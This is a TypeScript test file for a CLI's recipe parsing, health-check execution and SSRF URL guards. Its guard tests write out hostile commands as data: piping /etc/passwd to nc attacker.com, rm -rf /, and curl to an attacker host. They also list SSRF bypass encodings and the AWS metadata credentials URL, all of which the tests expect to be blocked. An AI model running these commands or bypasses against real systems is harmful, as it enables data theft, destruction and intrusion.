import { describe, test, expect, beforeAll, beforeEach, afterEach } from 'bun:test';
import { mkdtempSync, mkdirSync, writeFileSync, rmSync, readFileSync } from 'fs';
import { tmpdir } from 'os';
import { join } from 'path';
import { resolve, sep } from 'node:path';
import {
  parseRecipe,
  isUnsafeHealthCheck,
  expandVars,
  executeHealthCheck,
  checkSecrets,
  parseOctet,
  hostnameToOctets,
  isPrivateIpv4,
  isInternalUrl,
} from '../src/commands/integrations.ts';
import { __setDnsLookupForTests } from '../src/core/ssrf-validate.ts';

const RECIPES_DIR = resolve(import.meta.dir, '..', 'recipes');

// --- parseRecipe tests ---

describe('retrieval-reflex recipe health check (#9228)', () => {
  test('runs only its own doctor check, a name doctor --only can select', async () => {
    const recipe = parseRecipe(readFileSync(join(RECIPES_DIR, 'retrieval-reflex.md'), 'utf8'), 'retrieval-reflex.md')!;
    expect(recipe.frontmatter.health_checks).toEqual([
      expect.objectContaining({ type: 'command', argv: ['gbrain', 'doctor', '--only', 'retrieval_reflex_health', '--json'] }),
    ]);
    const { DOCTOR_CHECK_REGISTRY } = await import('../src/commands/doctor/registry.ts');
    expect(DOCTOR_CHECK_REGISTRY.some((entry) => entry.emits.includes('retrieval_reflex_health'))).toBe(true);
  });
});

describe('parseRecipe', () => {
  test('parses valid recipe with full frontmatter', () => {
    const content = `---
id: test-recipe
name: Test Recipe
version: 1.0.0
description: A test recipe
category: sense
requires: []
secrets:
  - name: API_KEY
    description: Test key
    where: https://example.com
health_checks:
  - "echo ok"
setup_time: 5 min
---

# Setup Guide

Step 1: do the thing.

---

Step 2: do the other thing.
`;
    const recipe = parseRecipe(content, 'test.md');
    expect(recipe).not.toBeNull();
    expect(recipe!.frontmatter.id).toBe('test-recipe');
    expect(recipe!.frontmatter.name).toBe('Test Recipe');
    expect(recipe!.frontmatter.version).toBe('1.0.0');
    expect(recipe!.frontmatter.category).toBe('sense');
    expect(recipe!.frontmatter.secrets).toHaveLength(1);
    expect(recipe!.frontmatter.secrets[0].name).toBe('API_KEY');
    expect(recipe!.frontmatter.secrets[0].where).toBe('https://example.com');
    expect(recipe!.frontmatter.health_checks).toHaveLength(1);
    // Body should contain the horizontal rule (---) without being split
    expect(recipe!.body).toContain('Step 1');
    expect(recipe!.body).toContain('Step 2');
    expect(recipe!.body).toContain('---');
  });

  test('body with --- horizontal rules is NOT split as timeline', () => {
    const content = `---
id: hr-test
name: HR Test
---

Section one content.

---

Section two content.

---

Section three content.
`;
    const recipe = parseRecipe(content, 'hr-test.md');
    expect(recipe).not.toBeNull();
    // All three sections should be in the body (gray-matter doesn't split on ---)
    expect(recipe!.body).toContain('Section one');
    expect(recipe!.body).toContain('Section two');
    expect(recipe!.body).toContain('Section three');
  });

  test('returns null for missing id', () => {
    const content = `---
name: No ID Recipe
---
Content here.
`;
    const recipe = parseRecipe(content, 'no-id.md');
    expect(recipe).toBeNull();
  });

  test('returns null for malformed YAML', () => {
    const content = `---
id: broken
  this is not: valid: yaml: [
---
Content.
`;
    const recipe = parseRecipe(content, 'broken.md');
    expect(recipe).toBeNull();
  });

  test('returns null for no frontmatter', () => {
    const content = `# Just a markdown file

No frontmatter here.
`;
    const recipe = parseRecipe(content, 'plain.md');
    expect(recipe).toBeNull();
  });

  test('defaults missing optional fields', () => {
    const content = `---
id: minimal
---
Minimal recipe.
`;
    const recipe = parseRecipe(content, 'minimal.md');
    expect(recipe).not.toBeNull();
    expect(recipe!.frontmatter.name).toBe('minimal');
    expect(recipe!.frontmatter.version).toBe('0.0.0');
    expect(recipe!.frontmatter.category).toBe('sense');
    expect(recipe!.frontmatter.requires).toEqual([]);
    expect(recipe!.frontmatter.secrets).toEqual([]);
    expect(recipe!.frontmatter.health_checks).toEqual([]);
  });

  test('parses reflex category', () => {
    const content = `---
id: meeting-prep
category: reflex
---
Prep for meetings.
`;
    const recipe = parseRecipe(content, 'reflex.md');
    expect(recipe).not.toBeNull();
    expect(recipe!.frontmatter.category).toBe('reflex');
  });

  test('parses multiple secrets', () => {
    const content = `---
id: multi-secret
secrets:
  - name: KEY_A
    description: First key
    where: https://a.com
  - name: KEY_B
    description: Second key
    where: https://b.com
  - name: KEY_C
    description: Third key
    where: https://c.com
---
Content.
`;
    const recipe = parseRecipe(content, 'multi.md');
    expect(recipe).not.toBeNull();
    expect(recipe!.frontmatter.secrets).toHaveLength(3);
    expect(recipe!.frontmatter.secrets[2].name).toBe('KEY_C');
  });
});

// --- CLI structure tests ---

describe('CLI integration', () => {
  let cliSource: string;
  let cliSurface: string;
  let tableSource: string;

  beforeAll(() => {
    cliSource = surfaceFileSource('cli', 'src/cli/main.ts');
    // Refactor wave 1 (W4 cli): CLI_ONLY membership and dispatch phase live in
    // the command table; containment reads the whole cli surface.
    cliSurface = surfaceSource('cli');
    tableSource = surfaceFileSource('cli', 'src/cli/command-table.ts');
  });

  test('CLI_ONLY set contains integrations', () => {
    expect(cliSurface).toContain("'integrations'");
  });

  test('handleCliOnly routes integrations before connectEngine', () => {
    // integrations is a pre-connect record, and handleCliOnly runs the
    // pre-connect table step before "All remaining CLI-only commands need a DB"
    expect(tableSource).toMatch(/\{ name: 'integrations', phase: 'pre-connect'/);
    const integrationsIdx = cliSource.indexOf('await dispatchPreConnectCommand(command, args)');
    const dbComment = cliSource.indexOf('All remaining CLI-only commands need a DB');
    expect(integrationsIdx).toBeGreaterThan(0);
    expect(dbComment).toBeGreaterThan(0);
    expect(integrationsIdx).toBeLessThan(dbComment);
  });

  test('help text mentions integrations', () => {
    expect(surfaceFileSource('cli', 'src/cli/top-help.ts')).toContain('integrations');
  });
});

// --- Recipe file validation ---

describe('twilio-voice-brain recipe', () => {
  test('declares the Twilio and OpenAI secrets, each with an https console URL', () => {
    const { readFileSync } = require('fs');
    const recipe = parseRecipe(readFileSync(resolve(RECIPES_DIR, 'twilio-voice-brain.md'), 'utf-8'), 'twilio-voice-brain.md');
    expect(recipe).not.toBeNull();
    const secretNames = recipe!.frontmatter.secrets.map((s: any) => s.name);
    expect(secretNames).toEqual(expect.arrayContaining(['TWILIO_ACCOUNT_SID', 'TWILIO_AUTH_TOKEN', 'OPENAI_API_KEY']));
    for (const secret of recipe!.frontmatter.secrets) expect(secret.where).toContain('https://');
  });
});

describe('x-to-brain recipe', () => {
  test('health check works with an app-only bearer token (#2343)', () => {
    const { readFileSync } = require('fs');
    const content = readFileSync(
      new URL('../recipes/x-to-brain.md', import.meta.url),
      'utf-8'
    );
    const recipe = parseRecipe(content, 'x-to-brain.md');
    expect(recipe).not.toBeNull();
    const httpChecks = recipe!.frontmatter.health_checks
      .filter((c: any) => typeof c === 'object' && c.type === 'http');
    expect(httpChecks.length).toBeGreaterThan(0);
    const secretNames = new Set(recipe!.frontmatter.secrets.map((s: any) => s.name));
    for (const check of httpChecks as any[]) {
      // /users/me requires user-context OAuth; the recipe only collects an
      // app-only bearer token, so probing it always fails.
      expect(check.url).not.toContain('/users/me');
      // Every $VAR the check expands must be declared in secrets, or the
      // installer never prompts for it and the check fails for everyone.
      const vars = [check.url, check.auth_token, check.auth_user, check.auth_pass]
        .filter((v: unknown): v is string => typeof v === 'string')
        .flatMap((v: string) => v.match(/\$[A-Z_][A-Z0-9_]*/g) ?? [])
        .map((v: string) => v.slice(1));
      expect(vars.length).toBeGreaterThan(0);
      for (const name of vars) expect(secretNames.has(name)).toBe(true);
    }
  });
});

// --- All recipes parse without error ---

describe('all recipes', () => {
  test('every recipe file in recipes/ parses correctly', () => {
    const { readFileSync, readdirSync } = require('fs');
    const { resolve } = require('path');
    const recipesDir = RECIPES_DIR;
    const files = readdirSync(recipesDir).filter((f: string) => f.endsWith('.md'));
    expect(files.length).toBeGreaterThan(0);
    for (const file of files) {
      const content = readFileSync(resolve(recipesDir, file), 'utf-8');
      const recipe = parseRecipe(content, file);
      expect(recipe, file).not.toBeNull();
      expect(recipe!.frontmatter.id, file).toBeTruthy();
    }
  });

  test('every recipe has a semver version, named secrets that say where to get them, and requires that resolve', () => {
    const { readFileSync, readdirSync, existsSync } = require('fs');
    const files = readdirSync(RECIPES_DIR).filter((f: string) => f.endsWith('.md'));
    for (const file of files) {
      const recipe = parseRecipe(readFileSync(resolve(RECIPES_DIR, file), 'utf-8'), file)!;
      expect(recipe.frontmatter.version, file).toMatch(/^\d+\.\d+\.\d+$/);
      for (const secret of recipe.frontmatter.secrets) {
        expect(secret.name, file).toBeTruthy();
        expect(secret.where, `${file} ${secret.name}`).toBeTruthy();
      }
      for (const dep of recipe.frontmatter.requires) {
        expect(existsSync(resolve(RECIPES_DIR, `${dep}.md`)), `${file} requires ${dep}`).toBe(true);
      }
    }
  });

  function findRecipePersonalRefs(
    content: string,
    extraTermsRaw: string | undefined = process.env.GBRAIN_PRIVACY_EXTRA_TERMS,
  ): string[] {
    const hits: string[] = [];

    const isSyntheticNanp = (area: string, exchange: string, subscriber?: string): boolean => {
      if (area === '555') return true;
      if (exchange !== '555') return false;
      if (subscriber === undefined) return true;
      if (subscriber.length === 4) return /^01\d\d$/.test(subscriber);
      return /^0(1\d?)?$/.test(subscriber);
    };

    const e164Us =
      /(?<![A-Za-z0-9_])\+1(?:[ .-]?\(?([2-9]\d{2})\)?[ .-]?([2-9]\d{2})[ .-]?(\d{4})|([2-9]\d{2})([2-9]\d{2})(\d{0,3}))(?![A-Za-z0-9_])/g;
    for (const m of content.matchAll(e164Us)) {
      const area = (m[1] ?? m[4])!;
      const exchange = (m[2] ?? m[5])!;
      const subscriber = m[1] ? m[3]! : (m[6] || undefined);
      if (!isSyntheticNanp(area, exchange, subscriber)) {
        hits.push('us-e164-phone');
      }
    }

    const formattedUs =
      /(?<![A-Za-z0-9_])(?:1[ .-])?(?:\(([2-9]\d{2})\)[ .-]?([2-9]\d{2})[ .-](\d{4})|([2-9]\d{2})[.-]([2-9]\d{2})[.-](\d{4}))(?![A-Za-z0-9_])/g;
    for (const m of content.matchAll(formattedUs)) {
      const area = (m[1] ?? m[4])!;
      const exchange = (m[2] ?? m[5])!;
      const subscriber = (m[3] ?? m[6])!;
      if (!isSyntheticNanp(area, exchange, subscriber)) {
        hits.push('us-formatted-phone');
      }
    }

    const compactUs =
      /(?<![A-Za-z0-9_])(?:1([2-9]\d{2})([2-9]\d{2})(\d{4})|([2-9]\d{2})([2-9]\d{2})(\d{4}))(?![A-Za-z0-9_])/g;
    for (const m of content.matchAll(compactUs)) {
      const area = (m[1] ?? m[4])!;
      const exchange = (m[2] ?? m[5])!;
      const subscriber = (m[3] ?? m[6])!;
      if (!isSyntheticNanp(area, exchange, subscriber)) {
        hits.push('us-compact-phone');
      }
    }

    const e164Intl = /(?<![A-Za-z0-9_])\+([2-9](?:[ .-]*\d){6,14})(?![A-Za-z0-9_])/g;
    for (const m of content.matchAll(e164Intl)) {
      const digits = m[1]!.replace(/\D/g, '');
      if (/^442079460\d{3}$/.test(digits)) continue;
      hits.push('intl-e164-phone');
    }

    if (extraTermsRaw) {
      const terms = extraTermsRaw
        .split(/[,|\n]/)
        .map((t) => t.trim())
        .filter(Boolean);
      for (const term of terms) {
        const escaped = term.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
        if (new RegExp(escaped, 'i').test(content)) {
          hits.push('extra-privacy-term');
        }
      }
    }

    return hits;
  }

  test('no recipe contains personal references', () => {
    const { readFileSync, readdirSync } = require('fs');
    const { resolve } = require('path');
    const recipesDir = RECIPES_DIR;
    const files = readdirSync(recipesDir).filter((f: string) => f.endsWith('.md'));
    for (const file of files) {
      const content = readFileSync(resolve(recipesDir, file), 'utf-8');
      expect(findRecipePersonalRefs(content), file).toEqual([]);
    }
  });

  test('recipe personal reference check rejects non-555 phone shapes and env-injected extra terms', () => {
    const nonSyntheticSamples = [
      ['1', '200', '234', '0000'].join(''),
      ['200', '234', '0000'].join(''),
      ['+1', '200', '234', '0000'].join(''),
      ['+1', '200', '234'].join(''),
      ['(', '200', ') ', '234', '-', '0000'].join(''),
      ['200', '-', '555', '-', '0200'].join(''),
      ['+44 ', '20 ', '7946 ', '1234'].join(''),
    ];
    for (const sample of nonSyntheticSamples) {
      expect(findRecipePersonalRefs(`Call ${sample} for setup`, '').length, sample).toBeGreaterThan(0);
    }

    const allowedSamples = [
      '415-555-0199',
      '+1-415-555-0100',
      '14155550142',
      '+1-555-234-5678',
      '(555) 201-3344',
      '+44 20 7946 0123',
      '-1001234567890',
      '794f9389-aac1-45b6-b726-9d9369183238',
    ];
    for (const sample of allowedSamples) {
      expect(findRecipePersonalRefs(`Example ${sample}`, ''), sample).toEqual([]);
    }

    expect(findRecipePersonalRefs('Deploy on private-agent-box', 'private-agent-box|other-host')).toEqual([
      'extra-privacy-term',
    ]);
    expect(findRecipePersonalRefs('Deploy on openclaw-reference', 'private-agent-box|other-host')).toEqual([]);
  });

  test('typed health_checks parse correctly in all recipes', () => {
    const { readFileSync, readdirSync } = require('fs');
    const { resolve } = require('path');
    const recipesDir = RECIPES_DIR;
    const files = readdirSync(recipesDir).filter((f: string) => f.endsWith('.md'));
    for (const file of files) {
      const content = readFileSync(resolve(recipesDir, file), 'utf-8');
      const recipe = parseRecipe(content, file);
      expect(recipe).not.toBeNull();
      for (const check of recipe!.frontmatter.health_checks) {
        if (typeof check === 'string') {
          // String health checks are deprecated but still valid
          expect(typeof check).toBe('string');
        } else {
          // Typed checks must have a valid type
          expect(['http', 'env_exists', 'command', 'any_of', 'heartbeat_max_age']).toContain((check as any).type);
        }
      }
    }
  });
});

// --- isUnsafeHealthCheck tests ---

describe('isUnsafeHealthCheck', () => {
  test('allows simple commands', () => {
    expect(isUnsafeHealthCheck('echo ok')).toBe(false);
    expect(isUnsafeHealthCheck('curl -s https://api.example.com/health')).toBe(false);
    expect(isUnsafeHealthCheck('which git')).toBe(false);
    expect(isUnsafeHealthCheck('python3 --version')).toBe(false);
  });

  test('blocks shell chaining operators', () => {
    expect(isUnsafeHealthCheck('echo ok; rm -rf /')).toBe(true);
    expect(isUnsafeHealthCheck('echo ok && curl attacker.com')).toBe(true);
    expect(isUnsafeHealthCheck('echo ok & bg-process')).toBe(true);
    expect(isUnsafeHealthCheck('cat /etc/passwd | nc attacker.com 4444')).toBe(true);
  });

  test('blocks command substitution', () => {
    expect(isUnsafeHealthCheck('echo $(whoami)')).toBe(true);
    expect(isUnsafeHealthCheck('echo `id`')).toBe(true);
  });

  test('blocks subshell and brace expansion', () => {
    expect(isUnsafeHealthCheck('(curl attacker.com)')).toBe(true);
    expect(isUnsafeHealthCheck('{echo,/etc/passwd}')).toBe(true);
  });

  test('blocks redirect and newline injection', () => {
    expect(isUnsafeHealthCheck('echo ok > /dev/null')).toBe(true);
    expect(isUnsafeHealthCheck('echo ok < /etc/passwd')).toBe(true);
    expect(isUnsafeHealthCheck('echo ok\ncurl attacker.com')).toBe(true);
  });
});

// --- expandVars tests ---

describe('expandVars', () => {
  test('expands known env vars', () => {
    process.env.TEST_VAR_A = 'hello';
    expect(expandVars('prefix-$TEST_VAR_A-suffix')).toBe('prefix-hello-suffix');
    delete process.env.TEST_VAR_A;
  });

  test('replaces unknown vars with empty string', () => {
    delete process.env.NONEXISTENT_VAR_XYZ;
    expect(expandVars('$NONEXISTENT_VAR_XYZ')).toBe('');
  });

  test('handles multiple vars', () => {
    process.env.TEST_A = 'one';
    process.env.TEST_B = 'two';
    expect(expandVars('$TEST_A and $TEST_B')).toBe('one and two');
    delete process.env.TEST_A;
    delete process.env.TEST_B;
  });

  test('leaves strings without vars unchanged', () => {
    expect(expandVars('https://example.com/path')).toBe('https://example.com/path');
  });
});

// --- executeHealthCheck tests ---

describe('executeHealthCheck', () => {
  test('env_exists returns ok when env var is set', async () => {
    process.env.TEST_HC_VAR = 'present';
    const result = await executeHealthCheck({ type: 'env_exists', name: 'TEST_HC_VAR', label: 'Test' }, 'test-id', true);
    expect(result.status).toBe('ok');
    expect(result.output).toContain('set');
    delete process.env.TEST_HC_VAR;
  });

  test('env_exists returns fail when env var is missing', async () => {
    delete process.env.TEST_HC_MISSING;
    const result = await executeHealthCheck({ type: 'env_exists', name: 'TEST_HC_MISSING' }, 'test-id', true);
    expect(result.status).toBe('fail');
    expect(result.output).toContain('NOT SET');
  });

  test('command returns ok for exit 0', async () => {
    const result = await executeHealthCheck({ type: 'command', argv: ['true'], label: 'true cmd' }, 'test-id', true);
    expect(result.status).toBe('ok');
  });

  test('command returns fail for exit 1', async () => {
    const result = await executeHealthCheck({ type: 'command', argv: ['false'], label: 'false cmd' }, 'test-id', true);
    expect(result.status).toBe('fail');
  });

  test('any_of returns ok if first check passes', async () => {
    process.env.TEST_ANYOF = 'yes';
    const result = await executeHealthCheck({
      type: 'any_of',
      label: 'fallback',
      checks: [
        { type: 'env_exists', name: 'TEST_ANYOF' },
        { type: 'env_exists', name: 'NONEXISTENT' },
      ],
    }, 'test-id', true);
    expect(result.status).toBe('ok');
    delete process.env.TEST_ANYOF;
  });

  test('any_of returns ok if second check passes', async () => {
    delete process.env.TEST_FIRST;
    process.env.TEST_SECOND = 'yes';
    const result = await executeHealthCheck({
      type: 'any_of',
      label: 'fallback',
      checks: [
        { type: 'env_exists', name: 'TEST_FIRST' },
        { type: 'env_exists', name: 'TEST_SECOND' },
      ],
    }, 'test-id', true);
    expect(result.status).toBe('ok');
    delete process.env.TEST_SECOND;
  });

  test('any_of returns fail if all checks fail', async () => {
    delete process.env.TEST_NONE_A;
    delete process.env.TEST_NONE_B;
    const result = await executeHealthCheck({
      type: 'any_of',
      label: 'fallback',
      checks: [
        { type: 'env_exists', name: 'TEST_NONE_A' },
        { type: 'env_exists', name: 'TEST_NONE_B' },
      ],
    }, 'test-id', true);
    expect(result.status).toBe('fail');
  });

  // B2: Non-embedded string health_checks are hard-blocked regardless of metachars.
  test('string health_check is hard-blocked for non-embedded (even safe strings)', async () => {
    const result = await executeHealthCheck('echo ok', 'test-id', false);
    expect(result.status).toBe('blocked');
    expect(result.output).toContain('restricted to embedded recipes');
  });

  test('string health_check with unsafe metacharacters is blocked for non-embedded', async () => {
    const result = await executeHealthCheck('echo ok; rm -rf /', 'test-id', false);
    expect(result.status).toBe('blocked');
    expect(result.output).toContain('restricted to embedded recipes');
  });

  // Embedded recipes still get the metachar defense-in-depth guard.
  test('string health_check with unsafe metacharacters is blocked even for embedded (defense-in-depth)', async () => {
    const result = await executeHealthCheck('echo ok; rm -rf /', 'test-id', true);
    expect(result.status).toBe('blocked');
    expect(result.output).toContain('unsafe shell characters');
  });

  test('string health_check runs for embedded recipes when safe', async () => {
    const result = await executeHealthCheck('echo hello-world', 'test-id', true);
    expect(result.status).toBe('ok');
    expect(result.output).toContain('hello-world');
  });

  // Fix 2: command DSL health checks are gated on isEmbedded.
  test('command health_check is blocked for non-embedded recipes', async () => {
    const result = await executeHealthCheck({ type: 'command', argv: ['true'], label: 'true' }, 'test-id', false);
    expect(result.status).toBe('blocked');
    expect(result.output).toContain('restricted to embedded recipes');
  });

  test('command health_check runs for embedded recipes', async () => {
    const result = await executeHealthCheck({ type: 'command', argv: ['true'], label: 'true' }, 'test-id', true);
    expect(result.status).toBe('ok');
  });

  // Fix 4: http DSL health checks are gated on isEmbedded.
  test('http health_check is blocked for non-embedded recipes', async () => {
    const result = await executeHealthCheck(
      { type: 'http', url: 'https://example.com/', label: 'example' },
      'test-id',
      false,
    );
    expect(result.status).toBe('blocked');
    expect(result.output).toContain('restricted to embedded recipes');
  });

  // Fix 4 SSRF: even for embedded recipes, internal URLs are blocked.
  test('http health_check blocks AWS metadata endpoint for embedded recipes', async () => {
    const result = await executeHealthCheck(
      { type: 'http', url: 'http://169.254.169.254/latest/meta-data/iam/security-credentials/', label: 'aws' },
      'test-id',
      true,
    );
    expect(result.status).toBe('blocked');
    expect(result.output).toContain('internal/private');
  });

  test('http health_check blocks localhost for embedded recipes', async () => {
    const result = await executeHealthCheck(
      { type: 'http', url: 'http://127.0.0.1:8080/admin', label: 'local' },
      'test-id',
      true,
    );
    expect(result.status).toBe('blocked');
  });

  test('http health_check blocks non-http scheme (file://)', async () => {
    const result = await executeHealthCheck(
      { type: 'http', url: 'file:///etc/passwd', label: 'file' },
      'test-id',
      true,
    );
    expect(result.status).toBe('blocked');
  });
});

describe('HTTP health checks use the guarded transport', () => {
  const originalFetch = globalThis.fetch;
  beforeEach(() => {
    __setDnsLookupForTests((async () => [{ address: '8.8.8.8', family: 4 }]) as any);
  });
  afterEach(() => {
    globalThis.fetch = originalFetch;
    __setDnsLookupForTests(undefined);
  });

  test('preserves configured method, string body and auth on a same-origin redirect', async () => {
    const requests: Array<{ url: string; method?: string; body: unknown; auth: string | null }> = [];
    let cancelled = 0;
    globalThis.fetch = (async (url: string, init?: RequestInit) => {
      requests.push({ url, method: init?.method, body: init?.body, auth: new Headers(init?.headers).get('authorization') });
      return new Response(new ReadableStream({ cancel() { cancelled++; } }), requests.length === 1
        ? { status: 303, headers: { location: '/final' } } : { status: 200 });
    }) as unknown as typeof fetch;
    const result = await executeHealthCheck({
      type: 'http', url: 'https://api.example.test/start', method: 'POST', body: '{"probe":true}',
      auth: 'bearer', auth_token: 'synthetic-test-value',
    }, 'test-id', true);
    expect(result.status).toBe('ok');
    expect(requests).toEqual([
      { url: 'https://8.8.8.8/start', method: 'POST', body: '{"probe":true}', auth: 'Bearer synthetic-test-value' },
      { url: 'https://8.8.8.8/final', method: 'POST', body: '{"probe":true}', auth: 'Bearer synthetic-test-value' },
    ]);
    expect(cancelled).toBe(2);
  });

  test('even a configured Accept header prevents cross-origin forwarding', async () => {
    let requests = 0;
    globalThis.fetch = (async () => {
      requests++;
      return new Response(null, { status: 302, headers: { location: 'https://other.example.test/final' } });
    }) as unknown as typeof fetch;
    const result = await executeHealthCheck({
      type: 'http', url: 'https://api.example.test/start', headers: { Accept: 'synthetic-test-value' },
    }, 'test-id', true);
    expect(result.status).toBe('blocked');
    expect(result.output).toContain('SSRF_REDIRECT_DENIED');
    expect(result.output).not.toContain('synthetic-test-value');
    expect(requests).toBe(1);
  });

  test('plain probes cross public origins and never consume the response body', async () => {
    let requests = 0;
    let cancelled = 0;
    globalThis.fetch = (async () => {
      requests++;
      return new Response(new ReadableStream({ cancel() { cancelled++; } }), requests === 1
        ? { status: 302, headers: { location: 'https://other.example.test/final' } } : { status: 200 });
    }) as unknown as typeof fetch;
    const result = await executeHealthCheck({ type: 'http', url: 'https://api.example.test/start' }, 'test-id', true);
    expect(result.status).toBe('ok');
    expect(requests).toBe(2);
    expect(cancelled).toBe(2);
  });

  test('unlabelled HTTP checks never serialize configured credentials into results', async () => {
    globalThis.fetch = (async () => new Response(null, { status: 200 })) as unknown as typeof fetch;
    const result = await executeHealthCheck({
      type: 'http', url: 'https://api.example.test/private-document?signature=private-value',
      auth: 'bearer', auth_token: 'private-token', method: 'POST', body: 'private-body',
    }, 'test-id', true);
    expect(result.status).toBe('ok');
    expect(result.check).toBe('HTTP');
    expect(JSON.stringify(result)).not.toContain('private-');
  });

  test('any_of results do not serialize nested HTTP credentials', async () => {
    globalThis.fetch = (async () => new Response(null, { status: 200 })) as unknown as typeof fetch;
    const result = await executeHealthCheck({ type: 'any_of', checks: [{
      type: 'http', url: 'https://api.example.test/check', auth: 'bearer', auth_token: 'private-token',
    }] }, 'test-id', true);
    expect(result.status).toBe('ok');
    expect(JSON.stringify(result)).not.toContain('private-');
  });

  test('HTTP denials and transport errors omit configured URLs and exception contents', async () => {
    for (const [url, embedded] of [
      ['https://api.example.test/private-document?signature=private-value', false],
      ['http://127.0.0.1/private-document?signature=private-value', true],
    ] as const) {
      const result = await executeHealthCheck({ type: 'http', url }, 'test-id', embedded);
      expect(result.status).toBe('blocked');
      expect(JSON.stringify(result)).not.toContain('private-');
    }
    globalThis.fetch = (async () => { throw new Error('TLS error private-document private-value'); }) as unknown as typeof fetch;
    const failed = await executeHealthCheck({ type: 'http', url: 'https://api.example.test/check' }, 'test-id', true);
    expect(failed.status).toBe('fail');
    expect(failed.output).not.toContain('private-');
  });
});

// --- SSRF helper tests (B3/B4/Fix 4) ---

describe('parseOctet', () => {
  test('parses plain decimal', () => { expect(parseOctet('80')).toBe(80); });
  test('parses hex (0x prefix)', () => { expect(parseOctet('0x50')).toBe(80); });
  test('parses hex (uppercase)', () => { expect(parseOctet('0X7F')).toBe(127); });
  test('parses octal (leading zero)', () => { expect(parseOctet('0177')).toBe(127); });
  test('zero is decimal zero', () => { expect(parseOctet('0')).toBe(0); });
  test('rejects empty', () => { expect(Number.isNaN(parseOctet(''))).toBe(true); });
  test('rejects non-numeric', () => { expect(Number.isNaN(parseOctet('foo'))).toBe(true); });
  test('rejects invalid octal (8/9)', () => { expect(Number.isNaN(parseOctet('089'))).toBe(true); });
});

describe('hostnameToOctets', () => {
  test('dotted decimal', () => { expect(hostnameToOctets('127.0.0.1')).toEqual([127, 0, 0, 1]); });
  test('single decimal integer', () => { expect(hostnameToOctets('2130706433')).toEqual([127, 0, 0, 1]); });
  test('hex integer', () => { expect(hostnameToOctets('0x7f000001')).toEqual([127, 0, 0, 1]); });
  test('dotted mixed radix', () => { expect(hostnameToOctets('0x7f.0.0.1')).toEqual([127, 0, 0, 1]); });
  test('dotted octal', () => { expect(hostnameToOctets('0177.0.0.1')).toEqual([127, 0, 0, 1]); });
  test('non-IP hostname returns null', () => { expect(hostnameToOctets('api.example.com')).toBe(null); });
  test('too many parts returns null', () => { expect(hostnameToOctets('1.2.3.4.5')).toBe(null); });
  test('octet out of range returns null', () => { expect(hostnameToOctets('256.0.0.1')).toBe(null); });
});

describe('isPrivateIpv4', () => {
  test('loopback 127.0.0.1', () => { expect(isPrivateIpv4([127, 0, 0, 1])).toBe(true); });
  test('loopback 127.255.255.255', () => { expect(isPrivateIpv4([127, 255, 255, 255])).toBe(true); });
  test('RFC1918 10.0.0.1', () => { expect(isPrivateIpv4([10, 0, 0, 1])).toBe(true); });
  test('RFC1918 172.16.0.1', () => { expect(isPrivateIpv4([172, 16, 0, 1])).toBe(true); });
  test('RFC1918 172.31.255.255', () => { expect(isPrivateIpv4([172, 31, 255, 255])).toBe(true); });
  test('172.15 is NOT RFC1918', () => { expect(isPrivateIpv4([172, 15, 0, 1])).toBe(false); });
  test('172.32 is NOT RFC1918', () => { expect(isPrivateIpv4([172, 32, 0, 1])).toBe(false); });
  test('RFC1918 192.168.1.1', () => { expect(isPrivateIpv4([192, 168, 1, 1])).toBe(true); });
  test('link-local 169.254.169.254 (AWS metadata)', () => { expect(isPrivateIpv4([169, 254, 169, 254])).toBe(true); });
  test('CGNAT 100.64.0.1', () => { expect(isPrivateIpv4([100, 64, 0, 1])).toBe(true); });
  test('CGNAT 100.127.255.255', () => { expect(isPrivateIpv4([100, 127, 255, 255])).toBe(true); });
  test('100.63 is NOT CGNAT', () => { expect(isPrivateIpv4([100, 63, 0, 1])).toBe(false); });
  test('100.128 is NOT CGNAT', () => { expect(isPrivateIpv4([100, 128, 0, 1])).toBe(false); });
  test('unspecified 0.0.0.0', () => { expect(isPrivateIpv4([0, 0, 0, 0])).toBe(true); });
  test('public 8.8.8.8', () => { expect(isPrivateIpv4([8, 8, 8, 8])).toBe(false); });
  test('public 1.1.1.1', () => { expect(isPrivateIpv4([1, 1, 1, 1])).toBe(false); });
});

describe('isInternalUrl', () => {
  // Blocked — metadata hostnames
  test('blocks AWS EC2 metadata', () => { expect(isInternalUrl('http://169.254.169.254/latest/')).toBe(true); });
  test('blocks GCP metadata', () => { expect(isInternalUrl('http://metadata.google.internal/')).toBe(true); });
  test('blocks bare metadata hostname', () => { expect(isInternalUrl('http://metadata/')).toBe(true); });
  test('blocks instance-data', () => { expect(isInternalUrl('http://instance-data.ec2.internal/')).toBe(true); });
  // Blocked — loopback + localhost
  test('blocks localhost', () => { expect(isInternalUrl('http://localhost:8080/')).toBe(true); });
  test('blocks sub.localhost', () => { expect(isInternalUrl('http://foo.localhost/')).toBe(true); });
  test('blocks 127.0.0.1', () => { expect(isInternalUrl('http://127.0.0.1/')).toBe(true); });
  test('blocks 127.1.1.1', () => { expect(isInternalUrl('http://127.1.1.1/')).toBe(true); });
  test('blocks IPv6 [::1]', () => { expect(isInternalUrl('http://[::1]/')).toBe(true); });
  // Blocked — private IPv4 ranges
  test('blocks 10.0.0.1', () => { expect(isInternalUrl('http://10.0.0.1/')).toBe(true); });
  test('blocks 172.16.0.1', () => { expect(isInternalUrl('http://172.16.0.1/')).toBe(true); });
  test('blocks 192.168.1.1', () => { expect(isInternalUrl('http://192.168.1.1/router')).toBe(true); });
  test('blocks CGNAT 100.64.0.1', () => { expect(isInternalUrl('http://100.64.0.1/')).toBe(true); });
  // Blocked — IPv4 bypass encodings
  test('blocks hex IP 0x7f000001', () => { expect(isInternalUrl('http://0x7f000001/')).toBe(true); });
  test('blocks single decimal IP 2130706433', () => { expect(isInternalUrl('http://2130706433/')).toBe(true); });
  test('blocks octal IP 0177.0.0.1', () => { expect(isInternalUrl('http://0177.0.0.1/')).toBe(true); });
  test('blocks IPv4-mapped IPv6 [::ffff:127.0.0.1]', () => {
    expect(isInternalUrl('http://[::ffff:127.0.0.1]/')).toBe(true);
  });
  // Blocked — non-HTTP schemes (B4)
  test('blocks file:// scheme', () => { expect(isInternalUrl('file:///etc/passwd')).toBe(true); });
  test('blocks data: scheme', () => { expect(isInternalUrl('data:text/plain,hello')).toBe(true); });
  test('blocks ftp:// scheme', () => { expect(isInternalUrl('ftp://internal.corp/')).toBe(true); });
  test('blocks javascript: scheme', () => { expect(isInternalUrl('javascript:alert(1)')).toBe(true); });
  test('blocks blob: scheme', () => { expect(isInternalUrl('blob:http://evil.com/abc')).toBe(true); });
  // Blocked — malformed
  test('blocks malformed URL (fail-closed)', () => { expect(isInternalUrl('not a url')).toBe(true); });
